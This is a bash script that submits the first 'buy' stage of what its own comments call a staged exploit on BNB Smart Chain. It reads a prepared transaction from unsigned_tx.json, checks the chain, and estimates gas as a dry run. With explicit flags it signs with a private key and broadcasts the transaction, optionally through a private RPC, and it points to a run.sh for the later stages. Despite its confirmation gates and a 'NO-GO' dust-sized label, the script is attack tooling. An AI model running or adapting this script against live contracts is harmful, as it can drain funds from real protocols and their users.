#!/usr/bin/env bash
# Alternative guarded submitter for the unsigned_tx.json artifact (stage 1).
# Preflight + dry-run default. Broadcasting requires CONFIRM_BROADCAST=YES and
# --broadcast. Uses PRIVATE_KEY from env only; never stores keys.
# For full staged exploit use run.sh STAGE=1/2/3 instead.
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
TX_JSON="${TX_JSON:-${SCRIPT_DIR}/unsigned_tx.json}"
RPC_URL="${RPC_URL:-${BSC_RPC_URL:-https://bsc-dataseed.binance.org}}"
CHAIN=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$CHAIN" != "56" ]]; then
  echo "ABORT: chain id $CHAIN != 56" >&2
  exit 3
fi

# Parse unsigned tx JSON; placeholders must be replaced by the user.
FROM=$(jq -r '.from // empty' "$TX_JSON")
TO=$(jq -r '.to // empty' "$TX_JSON")
VALUE=$(jq -r '.value // "0x0"' "$TX_JSON")
DATA=$(jq -r '.data // empty' "$TX_JSON")
if [[ -z "$TO" || -z "$DATA" || -z "$FROM" || "$FROM" == *"REPLACE"* || "$TO" == *"REPLACE"* || "$DATA" == *"REPLACE"* ]]; then
  echo "ABORT: unsigned_tx.json still contains empty/REPLACE placeholders; set from/to/data" >&2
  exit 2
fi
echo "preflight: chain=56 from=$FROM to=$TO value=$VALUE data_len=${#DATA}"
# Dry-run estimate (never broadcasts)
if ! cast estimate "$TO" "$DATA" --value "$VALUE" --from "$FROM" --rpc-url "$RPC_URL" >/dev/null 2>&1; then
  echo "note: eth_estimateGas failed (e.g. placeholder/cooldown/deadline); inspect before any broadcast" >&2
fi
if [[ "${1:-}" != "--broadcast" ]]; then
  echo "DRY-RUN COMPLETE: no transaction broadcast. This tx is the 0.00002 BNB buy stage of a ~$0.02 NO-GO dust exploit."
  exit 0
fi
if [[ "${CONFIRM_BROADCAST:-}" != "YES" ]]; then
  echo "ABORT: --broadcast requires CONFIRM_BROADCAST=YES" >&2
  exit 7
fi
if [[ -z "${PRIVATE_KEY:-}" ]]; then
  echo "ABORT: PRIVATE_KEY env var required to sign" >&2
  exit 2
fi
if [[ -n "${PRIVATE_RPC_URL:-}" ]]; then RPC_URL="$PRIVATE_RPC_URL"; fi
cast send "$TO" "$DATA" --value "$VALUE" --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL" --chain 56 --async
